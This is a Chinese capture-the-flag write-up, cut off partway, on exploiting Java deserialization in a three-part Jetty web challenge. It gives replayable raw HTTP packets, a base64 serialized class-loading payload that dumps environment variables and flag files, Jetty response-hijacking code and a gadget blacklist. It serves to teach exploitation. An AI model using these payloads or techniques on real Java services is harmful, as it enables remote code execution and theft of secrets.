# ISCTF 2026 · Web · 小蓝鲨的书屋 Writeup

- 出题人：moon
- 题目：小蓝鲨的书屋（超级简单的三重挑战）
- 目标：`http://110.42.47.164:32005/`
- flag：`ISCTF{023869801e2a9c00ec05f8be86db9ef6}`

> 本文所有交互一律以**原始数据包**形式给出，直接粘贴即可复现。

---

## 0x00 一句话结论

lobby 只在 `/offer` 里比对了三句"铭文"字符串，而这三句铭文分别被写死在三个书的 jar 里。
三本书各自给了一条**反序列化 / 反射**的入口：`/cc/` 是黑名单 ObjectInputStream、`/random/` 是无防护 ObjectInputStream（c3p0 依赖）、`/reflect/` 是一个会 `defineClass` 的 `Carrier`。
把三条链分别打通，每本书就会把对应的铭文交给 lobby，三本齐亮 → `/door` 输出 flag。

---

## 0x01 侦察

### 首页

```http
GET / HTTP/1.1
Host: 110.42.47.164:32005
Connection: close

```

```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8
Content-Length: 4508
Server: Jetty(11.0.24)

<!doctype html>
<html lang="zh">
...
    <a class="tome cc" href="/cc/">
      ...
      <span class="leaf right"><em>未点亮</em></span>
    <a class="tome random" href="/random/">
      ...
      <span class="leaf right"><em>未点亮</em></span>
    <a class="tome reflect" href="/reflect/">
      ...
      <span class="leaf right"><em>未点亮</em></span>
  <a class="door dim">暗门还关着 · 三本书都还没点头</a>
```

### 进度与暗门

```http
GET /progress HTTP/1.1
Host: 110.42.47.164:32005
Connection: close

```

```http
HTTP/1.1 200 OK
Content-Type: text/plain;charset=utf-8
Content-Length: 23

cc=0 random=0 reflect=0
```

```http
GET /door HTTP/1.1
Host: 110.42.47.164:32005
Connection: close

```

```http
HTTP/1.1 200 OK
Content-Type: text/plain;charset=utf-8
Content-Length: 4

shut
```

### 三本书的页面

```http
GET /cc/ HTTP/1.1
Host: 110.42.47.164:32005
Connection: close

```

```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8
Content-Length: 1287

<!doctype html>
<html lang="zh"><head><meta charset="utf-8"><title>你真的会 CC 链吗</title>
...
<form method="post" action="">
  <textarea name="b64" placeholder="rO0AB..."></textarea>
  <button type="submit">投进这本书</button>
</form>
```

`/random/`（标题「可莉炸弹！！！」，1315 字节）、`/reflect/`（标题「反射要怎么绕过呢」，1302 字节）表单结构完全一致，只有 `/reflect/` 多一行 `<p><a href="latch.jar">latch.jar</a></p>`。

三本书都只收 `b64` 一个参数，且必须以 `rO0` 开头（Java 序列化流的 Base64）。

### 附件

```http
GET /reflect/latch.jar HTTP/1.1
Host: 110.42.47.164:32005
Connection: close

```

```http
HTTP/1.1 200 OK
Content-Type: application/java-archive
Content-Length: 2019
Content-Disposition: attachment; filename="latch.jar"

PK...
```

jar 里只有一个类：`ctf/blueshark/book/Carrier.class`（`Created-By: 21.0.12.1 Eclipse Adoptium`）。

---

## 0x02 latch.jar 逆向：一个会 defineClass 的开关

`Carrier` 全文逻辑（反编译后还原）：

```java
public final class Carrier implements Serializable {
    private final byte[] code;

    public Carrier(byte[] code) { this.code = code; }

    private void readObject(ObjectInputStream in) throws Exception {
        in.defaultReadObject();
        String n = name(this.code);
        Class<?> cls = new Carrier.Loader().define(n, this.code);
        cls.getMethod("open", new Class[0]).invoke(null, new Object[0]);
    }

    static String name(byte[] b) {          // 只读常量池，取 this_class
        if (b == null || b.length < 10) throw new IllegalArgumentException("bad class");
        if ((b[0] & 0xff) != 0xCA || (b[1] & 0xff) != 0xFE) throw new IllegalArgumentException("bad class");
        int cpCount = u2(b, 8);
        // 只放行 tag 1/7/8/16/19/20/3/4/9/10/11/12/17/18/5/6/15
        // 其余（2/13/14）直接抛 "bad class"
        ...
        String cn = names[u2(b, thisClassOff + 2)];
        if (cn.indexOf('/') >= 0 || !cn.matches("[A-Za-z][A-Za-z0-9]{0,40}"))
            throw new IllegalArgumentException("plain name only");
        return cn;
    }

    static final class Loader extends ClassLoader {
        Class<?> define(String name, byte[] b) { return defineClass(name, b, 0, b.length); }
    }
}
```

结论：**反序列化一个 `Carrier` 等价于在目标 JVM 里定义任意一个"默认包、类名纯字母数字、≤41 字符"的类，并立刻反射调用它的 `public static void open()`**。

`name()` 的两道校验都不是安全边界，只是把包名限死在默认包：

- 必须是 `CAFEBABE`；
- 常量池里只允许出现有限几种 tag（挡住 `MethodHandle`/`MethodType` 这类新常量，防止打 invokedynamic）；
- `this_class` 解析出来的类名不含 `/`，且匹配 `[A-Za-z][A-Za-z0-9]{0,40}`。

也就是说，`reflect` 这本书把"任意代码执行"直接送给了我们，剩下的只是**怎么把结果读回来**。

---

## 0x03 拿到回显：劫持当前 Jetty 响应

`/reflect/` 的 POST 默认一律 `303 See Other` + `Location: /` + 空 body，异常也被吞掉，payload 里 `throw` 什么都看不见。

但 payload 是跑在**处理本次请求的那条 Jetty 线程**上的，于是可以直接拿到当前连接的 `HttpChannel`，把响应改写成 200 并写入任意内容：

```java
static void out(String s) throws Exception {
    Object conn = Class.forName("org.eclipse.jetty.server.HttpConnection")
                        .getMethod("getCurrentConnection").invoke(null);
    Object ch   = conn.getClass().getMethod("getHttpChannel").invoke(conn);
    Object resp = ch.getClass().getMethod("getResponse").invoke(ch);
    resp.getClass().getMethod("setStatus", int.class).invoke(resp, 200);
    resp.getClass().getMethod("setContentType", String.class)
        .invoke(resp, "text/plain;charset=utf-8");
    Object w = resp.getClass().getMethod("getWriter").invoke(resp);
    w.getClass().getMethod("print", String.class).invoke(w, s);
    w.getClass().getMethod("flush").invoke(w);
}
```

`open()` 里调一次 `out("HIJACK_OK")`，就能看到：

```http
HTTP/1.1 200 OK
Content-Type: text/plain;charset=utf-8
Content-Length: 9
Server: Jetty(11.0.24)

HIJACK_OK
```

注意入口必须是 `HttpConnection.getCurrentConnection()`；换成 `ContextHandler.getCurrentContext().getRequest()` 拿到的 `Request` 回溯不到 `Response`，会静默失败。

有了这个通道，`/reflect/` 就从"盲打"变成了**任意代码执行 + 任意读**。

### 顺手 dump 出全部源码

用一个默认包类把 classpath 上的 jar 读出来（`java.class.path` = `reflect.jar`），每个 entry 输出 name + size + base64；再写一份遍历进程、env、`/tmp`、`/opt/bookshop` 的清单，一次请求全部带回来：

```http
POST /reflect/ HTTP/1.1
Host: 110.42.47.164:32005
Content-Type: application/x-www-form-urlencoded
Content-Length: 8262
Connection: close

b64=rO0ABXNyABpjdGYuYmx1ZXNoYXJrLmJvb2suQ2FycmllcgAAAAAAAAABAgABWwAEY29kZXQAAltCeHB1cgACW0Ks8xf4BghU4AIAAHhwAAAXlcr%2Bur4AAAA3AWYKAAIAAwcABAwABQAGAQAQamF2YS9sYW5nL09iamVjdAEABjxpbml0PgEAAygpVgoACAAJBwAKDAALAAwBAA9qYXZhL2xhbmcvQ2xhc3MBAAdmb3JOYW1lAQAlKExqYXZhL2xhbmcvU3RyaW5nOylMamF2YS9sYW5nL0NsYXNzOwoACAAODAAPABABAAlnZXRNZXRob2QBAEAoTGphdmEvbGFuZy9TdHJpbmc7W0xqYXZhL2xhbmcvQ2xhc3M7KUxqYXZhL2xhbmcvcmVmbGVjdC9NZXRob2Q7CgASABMHABQMABUAFgEAGGphdmEvbGFuZy9yZWZsZWN0L01ldGhvZAEABmludm9rZQEAOShMamF2YS9sYW5nL09iamVjdDtbTGphdmEvbGFuZy9PYmplY3Q7KUxqYXZhL2xhbmcvT2JqZWN0OwcAGAEAE2phdmEvbGFuZy9UaHJvd2FibGUKAAIAGgwAGwAcAQAIZ2V0Q2xhc3MBABMoKUxqYXZhL2xhbmcvQ2xhc3M7CgASAB4MAB8AIAEADXNldEFjY2Vzc2libGUBAAQoWilWCAAiAQAnb3JnLmVjbGlwc2UuamV0dHkuc2VydmVyLkh0dHBDb25uZWN0aW9uCAAkAQAUZ2V0Q3VycmVudENvbm5lY3Rpb24KACYAJwcAKAwAKQAqAQABSwEAAnN0AQA4KExqYXZhL2xhbmcvU3RyaW5nO0xqYXZhL2xhbmcvU3RyaW5nOylMamF2YS9sYW5nL09iamVjdDsIACwBAA5nZXRIdHRwQ2hhbm5lbAoAJgAuDAAvADABAANpbnYBADgoTGphdmEvbGFuZy9PYmplY3Q7TGphdmEvbGFuZy9TdHJpbmc7KUxqYXZhL2xhbmcvT2JqZWN0OwgAMgEAC2dldFJlc3BvbnNlCAA0AQAJc2V0U3RhdHVzCQA2ADcHADgMADkAOgEAEWphdmEvbGFuZy9JbnRlZ2VyAQAEVFlQRQEAEUxqYXZhL2xhbmcvQ2xhc3M7CgA2ADwMAD0APgEAB3ZhbHVlT2YBABYoSSlMamF2YS9sYW5nL0ludGVnZXI7CABAAQAOc2V0Q29udGVudFR5cGUHAEIBABBqYXZhL2xhbmcvU3RyaW5nCABEAQAYdGV4dC9wbGFpbjtjaGFyc2V0PXV0Zi04CABGAQAJZ2V0V3JpdGVyCABIAQAFcHJpbnQIAEoBAAVmbHVzaAcATAEADGphdmEvaW8vRmlsZQoASwBODAAFAE8BABUoTGphdmEvbGFuZy9TdHJpbmc7KVYKAEsAUQwAUgBTAQAGaXNGaWxlAQADKClaCgBLAFUMAFYAVwEABmxlbmd0aAEAAygpSgcAWQEAF2phdmEvaW8vRmlsZUlucHV0U3RyZWFtCgBYAFsMAAUAXAEAEShMamF2YS9pby9GaWxlOylWCgBYAF4MAF8AYAEABHJlYWQBAAcoW0JJSSlJCgBYAGIMAGMABgEABWNsb3NlCABlAQAFVVRGLTgKAEEAZwwABQBoAQAZKFtCSUlMamF2YS9sYW5nL1N0cmluZzspVgoASwBqDABrAGwBAARsaXN0AQAVKClbTGphdmEvbGFuZy9TdHJpbmc7CgBuAG8HAHAMAHEAcgEAEGphdmEvdXRpbC9BcnJheXMBAARzb3J0AQAWKFtMamF2YS9sYW5nL09iamVjdDspVgoASwB0DAAFAHUBACMoTGphdmEvaW8vRmlsZTtMamF2YS9sYW5nL1N0cmluZzspVggAdwEAAAgAeQEAAiAgCgBBAHsMAHwAfQEABnJlcGVhdAEAFShJKUxqYXZhL2xhbmcvU3RyaW5nOwoAfwCABwCBDACCAIMBABdqYXZhL2xhbmcvU3RyaW5nQnVpbGRlcgEABmFwcGVuZAEALShMamF2YS9sYW5nL1N0cmluZzspTGphdmEvbGFuZy9TdHJpbmdCdWlsZGVyOwoASwCFDACGAFMBAAtpc0RpcmVjdG9yeQgAiAEABFtEXSAIAIoBAARbRl0gCACMAQACICgKAH8AjgwAggCPAQAcKEopTGphdmEvbGFuZy9TdHJpbmdCdWlsZGVyOwgAkQEAASkIAJMBAAEKCACVAQAEcHJvYwoAQQCXDACYAJkBAAZlcXVhbHMBABUoTGphdmEvbGFuZy9PYmplY3Q7KVoIAJsBAANzeXMIAJ0BAANkZXYKACYAnwwAoAChAQAEdHJlZQEALShMamF2YS9pby9GaWxlO0lMamF2YS9sYW5nL1N0cmluZ0J1aWxkZXI7W0kpVgoAfwADCACkAQAIIyMjIEVOVgoKAKYApwcAqAwAqQCqAQAQamF2YS9sYW5nL1N5c3RlbQEABmdldGVudgEAESgpTGphdmEvdXRpbC9NYXA7CwCsAK0HAK4MAK8AsAEADWphdmEvdXRpbC9NYXABAAhlbnRyeVNldAEAESgpTGphdmEvdXRpbC9TZXQ7CwCyALMHALQMALUAtgEADWphdmEvdXRpbC9TZXQBAAhpdGVyYXRvcgEAFigpTGphdmEvdXRpbC9JdGVyYXRvcjsLALgAuQcAugwAuwBTAQASamF2YS91dGlsL0l0ZXJhdG9yAQAHaGFzTmV4dAsAuAC9DAC%2BAL8BAARuZXh0AQAUKClMamF2YS9sYW5nL09iamVjdDsHAMEBABNqYXZhL3V0aWwvTWFwJEVudHJ5CwDAAMMMAMQAvwEABmdldEtleQgAxgEAAT0LAMAAyAwAyQC%2FAQAIZ2V0VmFsdWUIAMsBAAojIyMgUFJPUFMKCgCmAM0MAM4AzwEADWdldFByb3BlcnRpZXMBABgoKUxqYXZhL3V0aWwvUHJvcGVydGllczsKANEA0gcA0wwA1ACwAQAUamF2YS91dGlsL1Byb3BlcnRpZXMBAAZrZXlTZXQKAH8A1gwAggDXAQAtKExqYXZhL2xhbmcvT2JqZWN0OylMamF2YS9sYW5nL1N0cmluZ0J1aWxkZXI7CgBBANkMAD0A2gEAJihMamF2YS9sYW5nL09iamVjdDspTGphdmEvbGFuZy9TdHJpbmc7CgCmANwMAN0A3gEAC2dldFByb3BlcnR5AQAmKExqYXZhL2xhbmcvU3RyaW5nOylMamF2YS9sYW5nL1N0cmluZzsIAOABAAgjIyMgQ1dEPQgA4gEAAS4KAEsA5AwA5QDmAQAPZ2V0QWJzb2x1dGVQYXRoAQAUKClMamF2YS9sYW5nL1N0cmluZzsIAOgBAAUvZmxhZwgA6gEACS9mbGFnLnR4dAgA7AEACS9hcHAvZmxhZwgA7gEADS9hcHAvZmxhZy50eHQIAPABAAovcm9vdC9mbGFnCADyAQAJL3RtcC9mbGFnCAD0AQAPL2NoYWxsZW5nZS9mbGFnCAD2AQAOL2hvbWUvY3RmL2ZsYWcIAPgBAAovZmxhZy9mbGFnCAD6AQANIyMjIEZMQUdDQU5ECgoAJgD8DAD9AP4BAAJyZAEAJyhMamF2YS9sYW5nL1N0cmluZztJKUxqYXZhL2xhbmcvU3RyaW5nOwgBAAEABCAtPiAIAQIBAAROT05FCgBBAQQMAQUA5gEABHRyaW0IAQcBAAwjIyMgTE9BREVSUwoHAQkBABFqYXZhL3V0aWwvVHJlZVNldAoBCAADCgEMAQ0HAQ4MAQ8AqgEAEGphdmEvbGFuZy9UaHJlYWQBABFnZXRBbGxTdGFja1RyYWNlcwsArADSCgEMARIMARMBFAEAFWdldENvbnRleHRDbGFzc0xvYWRlcgEAGSgpTGphdmEvbGFuZy9DbGFzc0xvYWRlcjsKAAgBFgwBFwDmAQAHZ2V0TmFtZQoApgEZDAEaARsBABBpZGVudGl0eUhhc2hDb2RlAQAVKExqYXZhL2xhbmcvT2JqZWN0OylJEgAAAR0MAR4A%2FgEAF21ha2VDb25jYXRXaXRoQ29uc3RhbnRzCgEIASAMASEAmQEAA2FkZAgBIwEAA0NMIAgBJQEABCBpZD0KAH8BJwwAggEoAQAcKEkpTGphdmEvbGFuZy9TdHJpbmdCdWlsZGVyOwgBKgEAFmN0Zi5ibHVlc2hhcmsuQm9va3Nob3AKAAgBLAwACwEtAQA9KExqYXZhL2xhbmcvU3RyaW5nO1pMamF2YS9sYW5nL0NsYXNzTG9hZGVyOylMamF2YS9sYW5nL0NsYXNzOwgBLwEACiBCT09LU0hPUD0KAAgBMQwBMgEzAQATZ2V0UHJvdGVjdGlvbkRvbWFpbgEAIigpTGphdmEvc2VjdXJpdHkvUHJvdGVjdGlvbkRvbWFpbjsKATUBNgcBNwwBOAE5AQAeamF2YS9zZWN1cml0eS9Qcm90ZWN0aW9uRG9tYWluAQANZ2V0Q29kZVNvdXJjZQEAHCgpTGphdmEvc2VjdXJpdHkvQ29kZVNvdXJjZTsKATsBPAcBPQwBPgE%2FAQAYamF2YS9zZWN1cml0eS9Db2RlU291cmNlAQALZ2V0TG9jYXRpb24BABAoKUxqYXZhL25ldC9VUkw7CAFBAQANIyMjIFRSRUVfQ1dECgoAfwFDDAFEAOYBAAh0b1N0cmluZwoAJgFGDAFHAE8BAANvdXQBAARDb2RlAQAPTGluZU51bWJlclRhYmxlAQANU3RhY2tNYXBUYWJsZQcBTAEAAltCBwFOAQACW0kHAVABABNbTGphdmEvbGFuZy9TdHJpbmc7AQAEb3BlbgcBUwEAFWphdmEvbGFuZy9DbGFzc0xvYWRlcgEAClNvdXJjZUZpbGUBAAZLLmphdmEBABBCb290c3RyYXBNZXRob2RzCAFYAQADAUABDwYBWgoBWwFcBwFdDAEeAV4BACRqYXZhL2xhbmcvaW52b2tlL1N0cmluZ0NvbmNhdEZhY3RvcnkBAJgoTGphdmEvbGFuZy9pbnZva2UvTWV0aG9kSGFuZGxlcyRMb29rdXA7TGphdmEvbGFuZy9TdHJpbmc7TGphdmEvbGFuZy9pbnZva2UvTWV0aG9kVHlwZTtMamF2YS9sYW5nL1N0cmluZztbTGphdmEvbGFuZy9PYmplY3Q7KUxqYXZhL2xhbmcvaW52b2tlL0NhbGxTaXRlOwEADElubmVyQ2xhc3NlcwEABUVudHJ5BwFiAQAlamF2YS9sYW5nL2ludm9rZS9NZXRob2RIYW5kbGVzJExvb2t1cAcBZAEAHmphdmEvbGFuZy9pbnZva2UvTWV0aG9kSGFuZGxlcwEABkxvb2t1cAAhACYAAgAAAAAABwABAAUABgABAUgAAAAdAAEAAQAAAAUqtwABsQAAAAEBSQAAAAYAAQAAAAUACAApACoAAQFIAAAARAADAAMAAAAYKrgABysDvQAItgANAQO9AAK2ABGwTQGwAAEAAAAUABUAFwACAUkAAAAGAAEAAAAGAUoAAAAGAAFVBwAXAAgALwAwAAEBSAAAAFIAAwADAAAAJSrHAAUBsCq2ABkrA70ACLYADU0sBLYAHSwqA70AArYAEbBNAbAAAQAGACEAIgAXAAIBSQAAAAYAAQAAAAcBSgAAAAcAAgZbBwAXAAgBRwBPAAEBSAAAAQMABgAFAAAAsBIhEiO4ACVMKxIruAAtTSwSMbgALU4ttgAZEjMEvQAIWQOyADVTtgANLQS9AAJZAxEAyLgAO1O2ABFXLbYAGRI%2FBL0ACFkDEkFTtgANLQS9AAJZAxJDU7YAEVcttgAZEkUDvQAItgANLQO9AAK2ABE6BBkEtgAZEkcEvQAIWQMSQVO2AA0ZBAS9AAJZAypTtgARVxkEtgAZEkkDvQAItgANGQQDvQACtgARV6cABEyxAAEAAACrAK4AFwACAUkAAAAqAAoAAAAKAAgACwAPAAwAFgANADsADgBbAA8AcgAQAJMAEQCrABIArwATAUoAAAAJAAL3AK4HABcAAAgA%2FQD%2BAAEBSAAAANgABgAHAAAAaLsAS1kqtwBNTSy2AFCZAAwstgBUCZSdAAUBsLsAWFkstwBaThu8CDoEAzYFFQUZBL6iACEtGQQVBRkEvhUFZLYAXVk2Bp4ADRUFFQZgNgWn%2F90ttgBhuwBBWRkEAxUFEmS3AGawTQGwAAIAAAAaAGUAFwAbAGQAZQAXAAIBSQAAACYACQAAABYACQAXABsAGAAkABkAKQAaACwAGwBSABwAVgAdAGUAHgFKAAAAIgAF%2FAAZBwBLAf4AEAcAWAcBSwEl%2FwASAAIHAEEBAAEHABcACACgAKEAAQFIAAAB2QAFAAoAAADdGwajAAktAy6dAASxAToEKrYAaToEpwAGOgWxGQTHAASxGQS4AG0ZBDoFGQW%2BNgYDNgcVBxUGogCmGQUVBzI6CC0DXC5bBGRPnQAEsbsAS1kqGQi3AHM6CSwbmgAIEnanAAkSeBu2AHq2AH4ZCbYAhJkACBKHpwAFEom2AH4ZCLYAflcZCbYAUJkAFywSi7YAfhkJtgBUtgCNEpC2AH5XLBKStgB%2BVxkJtgCEmQArGQgSlLYAlpoAIRkIEpq2AJaaABcZCBKctgCWmgANGQkbBGAsLbgAnoQHAaf%2FWbEAAQAPABUAGAAXAAIBSQAAADoADgAAACEADAAiAA8AIwAbACQAIQAlACYAJgBAACcATAAoAFgAKQCDACoAnwArAKYALADWACYA3AAuAUoAAACiAA4LAP8ACwAFBwBLAQcAfwcBTQcBTwABBwAXAgX%2BABAHAU8BAfwAGQcAQf8AFQAKBwBLAQcAfwcBTQcBTwcBTwEBBwBBBwBLAAEHAH%2F%2FAAUACgcASwEHAH8HAU0HAU8HAU8BAQcAQQcASwACBwB%2FBwBBTwcAf%2F8AAQAKBwBLAQcAfwcBTQcBTwcBTwEBBwBBBwBLAAIHAH8HAEEk%2BQA2%2BAAFAAkBUQAGAAEBSAAAAxUABwAHAAACC7sAf1m3AKJLKhKjtgB%2BV7gApbkAqwEAuQCxAQBMK7kAtwEAmQA0K7kAvAEAwADATSosuQDCAQDAAEG2AH4SxbYAfiy5AMcBAMAAQbYAfhKStgB%2BV6f%2FySoSyrYAfle4AMy2ANC5ALEBAEwruQC3AQCZACcruQC8AQBNKiy2ANUSxbYAfiy4ANi4ANu2AH4SkrYAflen%2F9YqEt%2B2AH67AEtZEuG3AE22AOO2AH4SkrYAflcQCb0AQVkDEudTWQQS6VNZBRLrU1kGEu1TWQcS71NZCBLxU1kQBhLzU1kQBxL1U1kQCBL3U0wqEvm2AH5XK00svj4DNgQVBB2iAD0sFQQyOgUZBREB9LgA%2BzoGKhkFtgB%2BEv%2B2AH4ZBscACRMBAacACBkGtgEDtgB%2BEpK2AH5XhAQBp%2F%2FDKhMBBrYAfle7AQhZtwEKTbgBC7kBEAEAuQCxAQBOLbkAtwEAmQCKLbkAvAEAwAEMOgQZBLYBEToFGQXHAAan%2F%2BAsGQW2ABm2ARUZBbgBGLoBHAAAtgEfmgAGp%2F%2FEKhMBIrYAfhkFtgAZtgEVtgB%2BEwEktgB%2BGQW4ARi2ASZXEwEpAxkFuAErOgYqEwEutgB%2BGQa2ATC2ATS2ATq2ANVXpwAFOgYqEpK2AH5Xp%2F9zKhMBQLYAfle7AEtZEuG3AE0DKgS8ClkDEHhPuACeKrYBQrgBRbEAAQG1AdYB2QAXAAIBSQAAAF4AFwAAADAACAAxAA8AMgBXADMAXgA0AJcANQCyADYA6AA3AO8AOAE3ADkBPwA6AUcAOwFpADwBcAA9AXgAPgGUAD8BtQBAAdsAQQHiAEIB5QBDAe0ARAIDAEUCCgBGAUoAAACMAA79AB0HAH8HALj6ADn8ABIHALj6ACz%2FAF8ABQcAfwcBTwcBTwEBAAD%2FACsABwcAfwcBTwcBTwEBBwBBBwBBAAEHAH%2F%2FAAQABwcAfwcBTwcBTwEBBwBBBwBBAAIHAH8HAEH%2FAA4AAgcAfwcBTwAA%2FQAdBwEIBwC4%2FQAiBwEMBwFSG%2FcARAcAFwH4AAkAAwFUAAAAAgFVAVYAAAAIAAEBWQABAVcBXwAAABIAAgDAAKwBYAYJAWEBYwFlABk%3D
```

关键回显：

```http
HTTP/1.1 200 OK
Content-Type: text/plain;charset=utf-8
Content-Length: 2555
Server: Jetty(11.0.24)

### ENV
HOME=/home/app
FLAG=ISCTF{023869801e2a9c00ec05f8be86db9ef6}
OLDPWD=/opt/bookshop
SHLVL=1
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
TMPDIR=/tmp
GOMAXPROCS=2
ISCTF_FLAG_ENV=FLAG
PWD=/opt/bookshop
LOBBY=http://127.0.0.1:8080
HOSTNAME=f68c19b7b3f4
### PROPS
java.specification.version=21
java.class.path=reflect.jar
java.vm.vendor=Alpine
os.name=Linux
sun.java.command=reflect.jar
user.home=/home/app
java.version.date=2025-01-21
java.home=/usr/lib/jvm/java-21-openjdk
file.encoding=UTF-8
user.name=app
java.io.tmpdir=/tmp
java.version=21.0.6
user.dir=/opt/bookshop
os.arch=amd64
jetty.git.hash=5dfc59a691b748796f922208956bd1f2794bcd16
java.class.version=65.0
### CWD=/opt/bookshop/.
### FLAGCAND
/flag -> NONE
/flag.txt -> NONE
/app/flag -> NONE
/app/flag.txt -> NONE
/root/flag -> NONE
/tmp/flag -> ISCTF{023869801e2a9c00ec05f8be86db9ef6}
/challenge/flag -> NONE
/home/ctf/flag -> NONE
/flag/flag -> NONE
### LOADERS
CL jdk.internal.loader.ClassLoaders$AppClassLoader id=1995265320
### TREE_CWD
[F] cc-rasp.jar     (14843)
[F] cc.jar          (3610966)
[F] lobby.jar       (2780662)
[F] random-rasp.jar (14843)
[F] random.jar      (4167339)
[F] reflect-rasp.jar(14843)
[F] reflect.jar     (3037011)
```

> 这里 env 里已经能看到 flag 了（`FLAG` 变量），但 `shut` 的门不会因为这个变 `open`——门只认 `Shelf` 的三本状态。要写完整的 WP，必须把三条链真打通。

架构也随之清楚：**一个 lobby（8080）+ 三个书容器（8081/8082/8083）**，每个容器只把自己的 jar 和 `*-rasp.jar` 放进 classpath。

- `lobby.jar` → 对外 8080，`GateServlet` 把 `/cc`、`/random`、`/reflect` 反代到 `127.0.0.1:8081·8082·8083`；
- `cc.jar` / `random.jar` / `reflect.jar` → 各自实现一本"书"；
- `*-rasp.jar` → 三份完全相同，`SharkRasp` + `Injector`，负责给 `java.lang.reflect.Method#invoke`、`Field#get/set`、`Files`、`Runtime` 等 19 个类插桩。

---

## 0x04 三关真正的判定逻辑

`lobby.jar` 里的 `Shelf` 是唯一的裁判：

```java
public final class Shelf {
    static final String[] BOOKS = {"cc", "random", "reflect"};
    static final String[] INSCRIPTIONS = {
        "FactoryTransformer#InstantiateFactory",
        "c3p0#PoolBackedDataSource",
        "IMPL_LOOKUP#staticFieldOffset"
    };
    static final ConcurrentHashMap<String, Boolean> SEEN = new ConcurrentHashMap<>();

    public static synchronized String offer(String book, String text) {
        int idx = index(book);
        if (!INSCRIPTIONS[idx].equals(text.trim()))
            return "the shelf does not recognize this inscription";
        SEEN.putIfAbsent(book, Boolean.TRUE);
        return already();
    }
    public static boolean open() { /* 三本都为 TRUE */ }
    public static String flag() { return Files.readString(Path.of(System.getenv("FLAG"))).trim(); }
}
```

`/offer` **只做字符串比对**，不校验你是用哪条链把这句话送过来的。三句话分别对应三本书的实现细节：

| 书 | 铭文 | 含义 |
| --- | --- | --- |
| `/cc/` | `FactoryTransformer#InstantiateFactory` | `ShelfNote` 里写死的 `INSCRIPTION` 字段值 |
| `/random/` | `c3p0#PoolBackedDataSource` | `KleeBook.INSCRIPTION`，要从 c3p0 对象里读出来 |
| `/reflect/` | `IMPL_LOOKUP#staticFieldOffset` | `ModuleGate.INSCRIPTION`，要把 `SharedSecrets` 反射开 |

铭文本身是抄在源码里的常量，但**每条链都必须真的走通**——`Shell.submit` 里的正则只放行 `[\p{IsHan}A-Za-z0-9#._:/(),\-]{1,80}`，而且必须由对应的 `Book` 类在通过它自己的检查之后调用。

---

## 0x05 第一本：`/cc/` —— 黑名单里的漏网之鱼

`cc.jar` 的入口：

```java
// ctf.blueshark.book.CcBook
protected void doPost(HttpServletRequest req, HttpServletResponse resp) {
    try {
        byte[] raw = body(req);                        // 取 b64 参数，必须 rO0 开头
        Object obj = SerialKiller.deserialize(raw);    // 带黑名单的 ObjectInputStream
        if (obj instanceof ShelfNote) {
            ((ShelfNote) obj).deliver();
        } else if (ShelfNote.spoken()) {
            Shell.submit("cc", ShelfNote.INSCRIPTION.getBytes(UTF_8));
        }
    } catch (Throwable ignored) { }
    resp.setStatus(303);
    resp.setHeader("Location", "/");
}

// ctf.blueshark.book.ShelfNote
public final class ShelfNote implements Serializable {
    public static final String INSCRIPTION = "FactoryTransformer#InstantiateFactory";
    private static final ThreadLocal<Boolean> SPOKEN = ThreadLocal.withInitial(() -> Boolean.FALSE);
    private byte[] spoken = INSCRIPTION.getBytes(UTF_8);

    public ShelfNote() { SPOKEN.set(Boolean.TRUE); }
    private void readObject(ObjectInputStream in) throws IOException, ClassNotFoundException {
        in.defaultReadObject();
    }
    public String deliver() { return Shell.submit("cc", this.spoken); }
}
```

`SerialKiller` 的黑名单是 13 条正则，全部指向 commons-collections / xalan / beanutils：

```
org\.apache\.commons\.collections\.Transformer$
org\.apache\.commons\.collections\.functors\.InvokerTransformer$
org\.apache\.commons\.collections\.functors\.ChainedTransformer$
org\.apache\.commons\.collections\.functors\.ConstantTransformer$
org\.apache\.commons\.collections\.functors\.InstantiateTransformer$
org\.apache\.commons\.collections4\....（同名 4 条）
org\.apache\.commons\.collections4\.comparators\.TransformingComparator$
com\.sun\.org\.apache\.xalan\.internal\.xsltc\.trax\.TemplatesImpl$
org\.apache\.commons\.beanutils\.BeanComparator$
```

它在 `resolveClass` 里 `pattern.matcher(name).find()`，命中就 `IOException("blocked " + name)`。

**但这本书根本不需要 gadget**：`ShelfNote` 自己就是 `Serializable`，构造函数把 `spoken` 字段填成铭文，`readObject` 只做 `defaultReadObject()`，`deliver()` 直接把 `this.spoken` 交给 `Shell`。黑名单没拦 `ctf.blueshark.book.ShelfNote`，于是**直接序列化一个空 `ShelfNote` 实例就够了**。

payload 用一行生成：

```java
Object note = Class.forName("ctf.blueshark.book.ShelfNote")
                    .getDeclaredConstructor().newInstance();
new ObjectOutputStream(out).writeObject(note);   // 123 字节
```

提交：

```http
POST /cc/ HTTP/1.1
Host: 110.42.47.164:32005
Content-Type: application/x-www-form-urlencoded
Content-Length: 170
Connection: close

b64=rO0ABXNyABxjdGYuYmx1ZXNoYXJrLmJvb2suU2hlbGZOb3RlAAAAAAAAAAECAAFbAAZzcG9rZW50AAJbQnhwdXIAAltCrPMX%2BAYIVOACAAB4cAAAACVGYWN0b3J5VHJhbnNmb3JtZXIjSW5zdGFudGlhdGVGYWN0b3J5
```

```http
HTTP/1.1 303 See Other
Location: /
Content-Length: 0
Server: Jetty(11.0.24)
```

`303` + 空 body 是这条路的正常表现（`CcBook` 无论成败都这么回）。真正的验收在 `/progress`。

---

## 0x06 第二本：`/random/` —— c3p0 的 `getUserOverrides`

`random.jar` 的入口：

```java
// ctf.blueshark.book.KleeBook
static final String INSCRIPTION = "c3p0#PoolBackedDataSource";

static String nested(Object back) throws Exception {
    Map<?, ?> m = (Map<?, ?>) back.getClass()
            .getMethod("getUserOverrides", new Class[0])
            .invoke(back, new Object[0]);
    Object v = m.get("word");
    return (v instanceof String) ? (String) v : null;
}

protected void doPost(HttpServletRequest req, HttpServletResponse resp) {
    try {
        Object back = new ObjectInputStream(new ByteArrayInputStream(body(req))).readObject();
        if (INSCRIPTION.equals(nested(back)))
            Shell.submit("random", INSCRIPTION.getBytes(UTF_8));
    } catch (Throwable ignored) { }
    resp.setStatus(303);
    resp.setHeader("Location", "/");
}
```

这本书**没有任何黑名单**，随便反序列化；但它会对读回来的对象做一件事：反射调 `getUserOverrides()`，再从这个 `Map` 里取 `"word"`。

能命中这两个条件的最顺手的类就是 c3p0 的 `WrapperConnectionPoolDataSource`：

- `getUserOverrides()` 直接返回它的 `userOverrides` 字段；
